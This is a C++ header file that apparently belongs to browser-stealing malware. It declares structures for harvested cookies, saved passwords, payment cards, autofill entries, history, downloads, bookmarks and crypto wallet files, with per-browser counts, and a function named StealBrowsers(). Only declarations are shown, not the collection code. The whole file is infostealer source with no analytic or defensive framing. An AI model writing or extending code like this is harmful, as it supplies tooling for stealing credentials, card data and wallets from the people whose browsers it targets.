#pragma once
#include <string>
#include <vector>

struct BrowserFile {
    std::string name;
    std::string data;
};

struct BrowserData {
    std::string name;
    std::string cookies;    // Netscape, solo este navegador (todas juntas)
    std::string passwords;
    std::string cards;
    std::string autofill;
    std::string history;
    std::string downloads;
    std::string bookmarks;
    std::vector<BrowserFile> wallets;
    long npw = 0;
    long nck = 0;
    long nskip = 0;
    long ncard = 0;
    long nhist = 0;
    long nauto = 0;
    long ndl = 0;
    long nbm = 0;
};

struct BrowserOut {
    std::string summary;
    std::vector<BrowserData> items;
    long npw = 0;
    long nck = 0;
    long nskip = 0;
    long ncard = 0;
    long nhist = 0;
    long nauto = 0;
    long ndl = 0;
    long nbm = 0;
    int nbrowsers = 0;
};

BrowserOut StealBrowsers();
